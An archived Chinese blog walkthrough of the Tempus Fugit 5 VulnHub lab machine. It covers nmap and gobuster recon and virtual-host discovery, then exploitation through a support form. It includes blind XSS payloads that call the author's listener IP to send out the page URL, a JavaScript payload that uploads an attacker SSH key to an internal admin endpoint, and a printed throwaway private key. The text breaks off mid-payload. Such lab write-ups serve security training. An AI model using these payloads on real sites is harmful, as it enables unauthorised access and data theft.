---
title: Tempus Fugit 5 靶机渗透
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/07/tempus-fugit-5-ba-ji-shen-tou
published_at: '2026-08-07'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: Tempus Fugit 5v2.ova 下载地址 https://www.vu…
license: 版权归原作者所有
content_hash: sha256:c00d0dea35c1d9689db2590971565b6f470fccbf86ba006eb7c691a28ca40b4c
---

> **原文标题**：Tempus Fugit 5 靶机渗透
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/07/tempus-fugit-5-ba-ji-shen-tou>
> **发布日期**：2026-08-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月7日2026年12月11日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Tempus Fugit 5v2.ova

## 下载地址

https://www.vulnhub.com/entry/tempus-fugit-52,433/

## 渗透过程

查看自己的ip :

```bash
ip a
┌──(kali㉿kali)-[~/Desktop]
└─$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:0c:29:e9:91:16 brd ff:ff:ff:ff:ff:ff
    inet 192.168.98.50/24 brd 192.168.98.255 scope global noprefixroute eth0
       valid_lft forever preferred_lft forever
    inet 192.168.98.128/24 brd 192.168.98.255 scope global secondary dynamic noprefixroute eth0
       valid_lft 1707sec preferred_lft 1707sec
    inet6 fe80::20c:29ff:fee9:9116/64 scope link proto kernel_ll
       valid_lft forever preferred_lft forever
3: docker0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default
    link/ether 02:42:24:b6:f3:bf brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
```

扫描网段：

```bash
sudo nmap -sn  192.168.98.50/24

Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:24 CST
Nmap scan report for 192.168.98.1
Host is up (0.00033s latency).
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.98.2
Host is up (0.00024s latency).
MAC Address: 00:50:56:F3:40:B0 (VMware)
Nmap scan report for 192.168.98.135
Host is up (0.00049s latency).
MAC Address: 00:0C:29:F7:A8:C5 (VMware)
Nmap scan report for 192.168.98.254
Host is up (0.00028s latency).
MAC Address: 00:50:56:E5:41:75 (VMware)
Nmap scan report for 192.168.98.50
Host is up.
Nmap scan report for 192.168.98.128
Host is up.
Nmap done: 256 IP addresses (6 hosts up) scanned in 6.01 seconds
```

对靶机进行端口扫描:

```bash
sudo nmap --min-rate 10000 192.168.98.135
```

```bash
 sudo nmap --min-rate 10000 192.168.98.135
[sudo] kali 的密码：
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:28 CST
Nmap scan report for 192.168.98.135
Host is up (0.0023s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 00:0C:29:F7:A8:C5 (VMware)
```

发现80端口开放，这是Web页面的端口。

详细信息扫描：指纹识别：

```bash
sudo nmap -sT -sC -sV -O -p22,80 192.168.98.135

Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:48 CST
Nmap scan report for 192.168.98.135
Host is up (0.0012s latency).

PORT   STATE  SERVICE VERSION
22/tcp closed ssh
80/tcp open   http    nginx
|_http-title: Welcome to nginx!
MAC Address: 00:0C:29:F7:A8:C5 (VMware)
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.87 seconds
```

-sT是对TCP协议进行扫描，-C是使用默认脚本，-sV是对服务进行指纹识别，-O是对系统进行识别，前面的扫描已经知道80端口开放，为什么要添加22这个没有开放的端口？

系统识别是要进行对比的，开放端口和未开放端口都会返回信息，nmap进行对比才能识别出操作系统的特征。

大致知道linux的版本，以及内核

继续进行扫描，漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p80,22 192.168.98.135

Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:30 CST
Nmap scan report for 192.168.98.135
Host is up (0.0010s latency).

PORT   STATE  SERVICE
22/tcp closed ssh
80/tcp open   http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-vuln-cve2011-3192:
|   VULNERABLE:
|   Apache byterange filter DoS
|     State: VULNERABLE
|     IDs:  BID:49303  CVE:CVE-2011-3192
|       The Apache web server is vulnerable to a denial of service attack when numerous
|       overlapping byte ranges are requested.
|     Disclosure date: 2011-08-19
|     References:
|       https://www.tenable.com/plugins/nessus/55976
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-3192
|       https://seclists.org/fulldisclosure/2011/Aug/175
|_      https://www.securityfocus.com/bid/49303
|_http-dombased-xss: Couldn't find any DOM based XSS.
MAC Address: 00:0C:29:F7:A8:C5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 76.21 seconds
```

漏洞脚本扫描到一个CVE，查看翻译：

```bash
当收到大量重叠字节范围请求时，Apache Web 服务器会遭受拒绝服务（DoS）攻击
```

拒绝服务，对我们没有用处。

TCP扫描：

```bash
 sudo nmap -sT -sV -sC 192.168.98.135
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sV -sC 192.168.98.135
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:36 CST
Nmap scan report for 192.168.98.135
Host is up (0.0044s latency).
Not shown: 999 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
80/tcp open  http    nginx
|_http-title: Welcome to nginx!
MAC Address: 00:0C:29:F7:A8:C5 (VMware)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.77 seconds
```

TCP 80端口是一个nginx页面托管服务

UDP扫描：

```bash
sudo nmap -sU --top-ports 100 192.168.98.135
```

```bash
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sU --top-ports 100 192.168.98.135
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 10:37 CST
Nmap scan report for 192.168.98.135
Host is up (0.0011s latency).
Not shown: 98 closed udp ports (port-unreach)
PORT    STATE         SERVICE
68/udp  open|filtered dhcpc
123/udp open          ntp
MAC Address: 00:0C:29:F7:A8:C5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 110.98 seconds
```

ntp是时间同步，DHCP 客户端，专门向局域网里的 **DHCP 服务器（dhcpd）** 申请网络参数：

- 获取 IP 地址
- 子网掩码
- 网关
- DNS 服务器地址

设备开机后，dhcpc 发 DHCP 广播请求，拿到分配的 IP，本机才能上网

信息收集阶段完成：

```bash
┌──(kali㉿kali)-[~]
└─$ curl 192.168.98.135
<!DOCTYPE html>
<html>
<head>
<title>Welcome to nginx!</title>
<style>
    body {
        width: 35em;
        margin: 0 auto;
        font-family: Tahoma, Verdana, Arial, sans-serif;
    }
</style>
</head>
<body>
<h1>Welcome to nginx!</h1>
<p>If you see this page, the nginx web server is successfully installed and
working. Further configuration is required.</p>

<p>For online documentation and support please refer to
<a href="http://nginx.org/">nginx.org</a>.<br/>
Commercial support is available at
<a href="http://nginx.com/">nginx.com</a>.</p>

<p><em>Thank you for using nginx, [email protected].</em></p>
</body>
</html>
```

nigix的初始页面。

![image-20260807104229870](./images/02.webp)

发现：

```bash
[email protected]
```

大致信息已经收集完毕，目前没有暴露出有效的信息，不妨进行目录扫描：

```bash
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://192.168.98.135
```

```bash
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://192.168.98.135
[sudo] kali 的密码：
===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.98.135
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
Progress: 220558 / 220558 (100.00%)
===============================================================
Finished
===============================================================
```

字典目录扫描没有命中。一直都是404。

不可能只有一个业务，我们可以尝试爆破一下业务子域：

```bash
curl 'http://192.168.98.135/' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6,fr-FR;q=0.5,fr;q=0.4' \
  -H 'Cache-Control: max-age=0' \
  -H 'Connection: keep-alive' \
  -H 'If-Modified-Since: Mon, 24 Feb 2020 19:13:42 GMT' \
  -H 'If-None-Match: W/"5e542066-274"' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' \
  --insecure
```

```bash
sudo gobuster vhost -u 192.168.98.135 --domain mofo.org --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' -H 'Accept-Language: zh-CN' -t 64
```

使用gobuster进行子域名进行爆破枚举

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo gobuster vhost -u 192.168.98.135 --domain mofo.org --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -a 'Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36' -H 'Accept-Language: zh-CN' -t 64
===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                       http://192.168.98.135
[+] Method:                    GET
[+] Threads:                   64
[+] Wordlist:                  /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
[+] User Agent:                Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36
[+] Timeout:                   10s
[+] Append Domain:             true
[+] Exclude Hostname Length:   false
===============================================================
Starting gobuster in VHOST enumeration mode
===============================================================
admin.mofo.org Status: 403 [Size: 151]
www.mofo.org Status: 200 [Size: 5730]
snap.mofo.org Status: 200 [Size: 1143]
#www.mofo.org Status: 400 [Size: 166]
#mail.mofo.org Status: 400 [Size: 166]
#smtp.mofo.org Status: 400 [Size: 166]
#pop3.mofo.org Status: 400 [Size: 166]
Progress: 114442 / 114442 (100.00%)
===============================================================
Finished
===============================================================
```

```bash
admin.mofo.org Status: 403 [Size: 151]
www.mofo.org Status: 200 [Size: 5730]
snap.mofo.org Status: 200 [Size: 1143]
```

修改/etc/hosts:

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nano /etc/hosts
[sudo] kali 的密码：

┌──(kali㉿kali)-[~/Desktop]
└─$ cat /etc/hosts
127.0.0.1   localhost
127.0.1.1   kali
::1     localhost ip6-localhost ip6-loopback
ff02::1     ip6-allnodes
ff02::2     ip6-allrouters

192.168.98.135 mofo.org admin.mofo.org www.mofo.org snap.mofo.org

┌──(kali㉿kali)-[~/Desktop]
└─$
```

打开绑定的域名：

```bash
欢迎
Mofo集团有限公司（MGL）拥有创业精神，使我们能够灵活响应客户需求。我们以积极进取的团队协作，提供创新且实用的解决方案，既满足项目需求，又符合客户的预算实际。我们的商业模式使我们能够在业内提供最优质的服务，并建立成功的客户关系。

MGL致力于营造一个鼓励协作、持续改进和社区参与的环境。作为一家响应迅速且灵活的工程公司，我们因热爱自己的工作而建立了良好的声誉。

我们致力于在最大限度提高所设计网络基础设施效率的同时，尽可能降低客户的建设与运营成本。

我们致力于在尊重环境可持续性的前提下，设计高标准的民用基础设施。同时，我们通过精心选择材料、降低能耗以及回收利用等方式，努力减少自身运营对环境的影响。

使命
我们的使命是凭借卓越、创新以及提供符合客户期望的高性价比解决方案，不断拓展良好的声誉。

幻想
为了建设更安全的明天，确保客户和社区拥有更美好的生活质量。

价值观
致力于可持续发展和环保行动，追求创新与卓越。致力于建设强大的社区，秉持尊重、尊严、公平、关爱、平等和自尊。

我们正在开发的新产品“Snap”将使客户能够监控其网站并即时截取快照。我们对此非常期待。如果您希望参与测试，请与我们联系。
```

基于Grav开发：

![image-20260808091743501](./images/03.webp)

要是能找到版本信息，可以找这个cms的公开漏洞。

snap.mofo.org:

![image-20260808091625137](./images/04.webp)

感觉有SSRF服务端请求伪造。

www.mofo.org的电子联系电子邮件是这个，也许是用户名：

[[email protected]](/cdn-cgi/l/email-protection)

![image-20260808091648415](./images/05.webp)

snap.mofo.org存在/support路径。

admin.mofo.org只允许内网访问：

![image-20260808091851462](./images/06.webp)

用snap.mofo.org能看到http://admin.mofo.org:

根据业务逻辑猜测路径

/home:

![image-20260808092055848](./images/07.webp)

http://mofo.org/key:

![image-20260808092210321](./images/08.webp)

http://admin.mofo.org/staff:

![image-20260808092840213](./images/09.webp)

后面的顾名思义就是日志了。

回看/support:

正常填写邮件是没问题。

![image-20260808093053242](./images/10.webp)

![image-20260808093144848](./images/11.webp)

强制要求填写描述和主题。

抓包：

![image-20260808094024776](./images/12.webp)

_csrf是为了防止跨站服务请求，尝试修改字段：

![image-20260808094158882](./images/13.webp)

_csrf字段修改为3333能提交，意味着后端校验不完善。

![image-20260808094304227](./images/14.webp)

字段为空也能提交。

可能存在换行注入，SSRF。

启用web托管服务监听80端口：

查看自己ip:

```bash
┌──(qingshu㉿localhost)-[~]
└─$ ip -br -4 a
lo               UNKNOWN        127.0.0.1/8 10.255.255.254/32
eth0             UP             172.21.182.66/20
```

监听80端口：

```bash
goshs -i 172.21.182.66 -p 80
```

![image-20260808101009335](./images/15.webp)

为三个字段准备三段payload

```bash
<img src='http://172.21.182.66/email-01'>
<img src='http://172.21.182.66/email-02'>
<img src='http://172.21.182.66/csrf-01'>
```

![image-20260808101705486](./images/16.webp)

url编码。

几分钟之后：

![image-20260808101829742](./images/17.webp)

_csrf字段存在csrf漏洞：

写javascript的payload:

```bash
<img src=x onerror="new Image().scr='http://172.21.182.66/csrf-01?u='+encodeURIComponent(location.href)">
```

![image-20260808104317971](./images/18.webp)

存在javascript执行能力

邮件投注入：CRLF注入

CR : /r

LF : /n

%0d%0a

![image-20260808104943126](./images/19.webp)

不行。

有快照功能和javascript执行能力。

通过javascript的xss盲打，操作admin.mofo.org:

创建ssh密钥：

```bash
ssh-keygen -t rsa -b 4096 -f ./id_rsa -C 'tempusfugit'
```

-t 指定加密算法，-b指定大小2048也可以。-f指定文件名及其存储路径，-C生存指定注释字段

```bash
┌──(qingshu㉿localhost)-[~]
└─$ ssh-keygen -t rsa -b 4096 -f ./id_rsa -C 'tempusfugit'
Generating public/private rsa key pair.
Enter passphrase for "./id_rsa" (empty for no passphrase):
Enter same passphrase again:
Your identification has been saved in ./id_rsa
Your public key has been saved in ./id_rsa.pub
The key fingerprint is:
SHA256:yag3oA7YnA/QeS4KH3mQwkGuVseD/lHH8zts9PhKEEE tempusfugit
The key's randomart image is:
+---[RSA 4096]----+
| .      .E       |
|o   o   . .      |
| o o + . =       |
|o.+o. oo..+      |
|+o=.o.. S. o     |
|o= B.o.   + +    |
|+ X +.o    B .   |
|.= * . .  o o    |
|. o .      ...   |
+----[SHA256]-----+

┌──(qingshu㉿localhost)-[~]
└─$ ls
fastcreak.txt  id_rsa  id_rsa.pub  reports  reshell.php  sshkey.txt

┌──(qingshu㉿localhost)-[~]
└─$ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----

┌──(qingshu㉿localhost)-[~]
└─$ cat id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQCtjSjTRJ7/7w1lP/5WGIUjvuE+qA+Ng1jaUvHyQ66H8ZLItS7hB0roW5WAyt9e9RCitOY2NopiQEAgEpVy/JfylJrcgHSlfMqxnvwY5XlJbbgmpszuODkb3RrMpvLs5N+AY8sUXOnVxxzz/vMBWuH8jOh40G34GMwfHi8b3LIRg8/XzGp2zmTdw1usmBbZpSuoOu/eM/ZHpgQNTDb3TAzAN7ivp1+nOG4wgcO7lTE/3ijrhZtOgtUPEJVxff3j4X1pnFO4Fask1AxrCyrEo9QmCA6ylHcLslQquArcfXFEfdem+0TMrpv3Gi6q4skjHMtWM5Et3BU5mff8EY0d4t5FgeP1NY6YdwmwBfFmz84/1b5HEkNVuhxDBiY/jTk5/EDHYxJe73JyUiwVJCCqM3XJq0EwN/zwqP0AnYTNblNXaGHTABAS7A3V3g9C1odQEqjbu/kvzXevtLW3Ugj95oYQ4tvBPkYkoIkEXEStiSRLKGTy6LYRcYo/NKkf6oyseepKOoV/tnHiCZqHk+C8CCNNR8WuUQwGvNPDRsYnA3O7Cl0lVxaKqqONuelQAezYFVzGpjYmyWHkIoRaUeGib2WmfgE6Dmli7CWaRQ1aAUjvpJIecYoXKb3XOK9SXGtUliV/CkBP0mcPpjOhmZbY3TZjaLokO23l1ArEpS3JR/Ym+Q== tempusfugit
```

公钥私钥都在。尝试写入admin.mofo.org/key

![image-20260808110747118](./images/20.webp)

```javascript
var xhr = new XMLHttpRequest();
var fd =new FormData();

var sshKeyContent = 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQCtjSjTRJ7/7w1lP/5WGIUjvuE+qA+Ng1jaUvHyQ66H8ZLItS7hB0roW5WAyt9e9RCitOY2NopiQEAgEpVy/JfylJrcgHSlfMqxnvwY5XlJbbgmpszuODkb3RrMpvLs5N+AY8sUXOnVxxzz/vMBWuH8jOh40G34GMwfHi8b3LIRg8/XzGp2zmTdw1usmBbZpSuoOu/eM/ZHpgQNTDb3TAzAN7ivp1+nOG4wgcO7lTE/3ijrhZtOgtUPEJVxff3j4X1pnFO4Fask1AxrCyrEo9QmCA6ylHcLslQquArcfXFEfdem+0TMrpv3Gi6q4skjHMtWM5Et3BU5mff8EY0d4t5FgeP1NY6YdwmwBfFmz84/1b5HEkNVuhxDBiY/jTk5/EDHYxJe73JyUiwVJCCqM3XJq0EwN/zwqP0AnYTNblNXaGHTABAS7A3V3g9C1odQEqjbu/kvzXevtLW3Ugj95oYQ4tvBPkYkoIkEXEStiSRLKGTy6LYRcYo/NKkf6oyseepKOoV/tnHiCZqHk+C8CCNNR8WuUQwGvNPDRsYnA3O7Cl0lVxaKqqONuelQAezYFVzGpjYmyWHkIoRaUeGib2WmfgE6Dmli7CWaRQ1aAUjvpJIecYoXKb3XOK9SXGtUliV/CkBP0mcPpjOhmZbY3TZjaLokO23l1ArEpS3JR/Ym+Q== tempusfugit';
var fileBlob = new Blob([sshKeyContent],{type: 'application/octet-stream'});

fd.append('file',fileBlob,'id_rsa.pub');
fd.append('Submit','Submit');

xhr.open('POST','http://admin.mofo.org/key',false);
xhr.send(fd);
```

然后合成一行，用img标签出发onerror:

```javascript
var xhr = new XMLHttpRequest();var fd =new FormData();var sshKeyContent = 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQCtjSjTRJ7/7w1lP/5WGIUjvuE+qA+Ng1jaUvHyQ66H8ZLItS7hB0roW5WAyt9e9RCitOY2NopiQEAgEpVy/JfylJrcgHSlfMqxnvwY5XlJbbgmpszuODkb3RrMpvLs5N+AY8sUXOnVxxzz/vMBWuH8jOh40G34GMwfHi8b3LIRg8/XzGp2zmTdw1usmBbZpSuoOu/eM/ZHpgQNTDb3TAzAN7ivp1+nOG4wgcO7lTE/3ijrhZtOgtUPEJVxff3j4X1pnFO4Fask1AxrCyrEo9QmCA6ylHcLslQquArcfXFEfdem+0TMrpv3Gi6q4skjHMtWM5Et3BU5mff8EY0d4t5FgeP1NY6YdwmwBfFmz84/1b5HEkNVuhxDBiY/jTk5/EDHYxJe73JyUiwVJCCqM3XJq0EwN/zwqP0AnYTNblNXaGHTABAS7A3V3g9C1odQEqjbu/kvzXevtLW3Ugj95oYQ4tvBPkYkoIkEXEStiSRLKGTy6LYRcYo/NKkf6oyseepKOoV/tnHiCZqHk+C8CCNNR8WuUQwGvNPDRsYnA3O7Cl0lVxaKqqONuelQAezYFVzGpjYmyWHkIoRaUeGib2WmfgE6Dmli7CWaRQ1aAUjvpJIecYoXKb3XOK9SXGtUliV/CkBP0mcPpjOhmZbY3TZjaLokO23l1ArEpS3JR/Ym+Q== tempusfugit';var fileBlob = new Blob([sshKeyContent],{type: 'application/octet-stream'});fd.append('file',fileBlob,'id_rsa.pub');fd.append('Submit','Submit');xhr.open('POST','http://admin.mofo.org/key',false);xhr.send(fd);
<img src=x onerror="var xhr = new XMLHttpRequest();var fd =new FormData();var sshKeyContent = 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQCtjSjTRJ7/7w1lP/5WGIUjvuE+qA+Ng1jaUvHyQ66H8ZLItS7hB0roW5WAyt9e9RCitOY2NopiQEAgEpVy/JfylJrcgHSlfMqxnvwY5XlJbbgmpszuODkb3RrMpvLs5N+AY8sUXOnVxxzz/vMBWuH8jOh40G34GMwfHi8b3LIRg8/XzGp2zmTdw1usmBbZpSuoOu/eM/ZHpgQNTDb3TAzAN7ivp1+nOG4wgcO7lTE/3ijrhZtOgtUPEJVxff3j4X1pnFO4Fask1AxrCyrEo9QmCA6ylHcLslQquArcfXFEfdem+0TMrpv3Gi6q4skjHMtWM5Et3BU5mff8EY0d4t5FgeP1NY6YdwmwBfFmz84/1b5HEkNVuhxDBiY/jTk5/EDHYxJe73JyUiwVJCCqM3XJq0EwN/zwqP0AnYTNblNXaGHTABAS7A3V3g9C1odQEqjbu/kvzXevtLW3Ugj95oYQ4tvBPkYkoIkEXEStiSRLKGTy6LYRcYo/NKkf6oyseepKOoV/tnHiCZqHk+C8CCNNR8WuUQwGvNPDRsYnA3O7Cl0lVxaKqqONuelQAezYFVzGpjYmyWHkIoRaUeGib2WmfgE6Dmli7CWaRQ1aAUjvpJIecYoXKb3XOK9SXGtUliV/CkBP0mcPpjOhmZbY3TZjaLokO23l1ArEpS3JR/Ym+Q== tempusfugit';var fileBlob = new 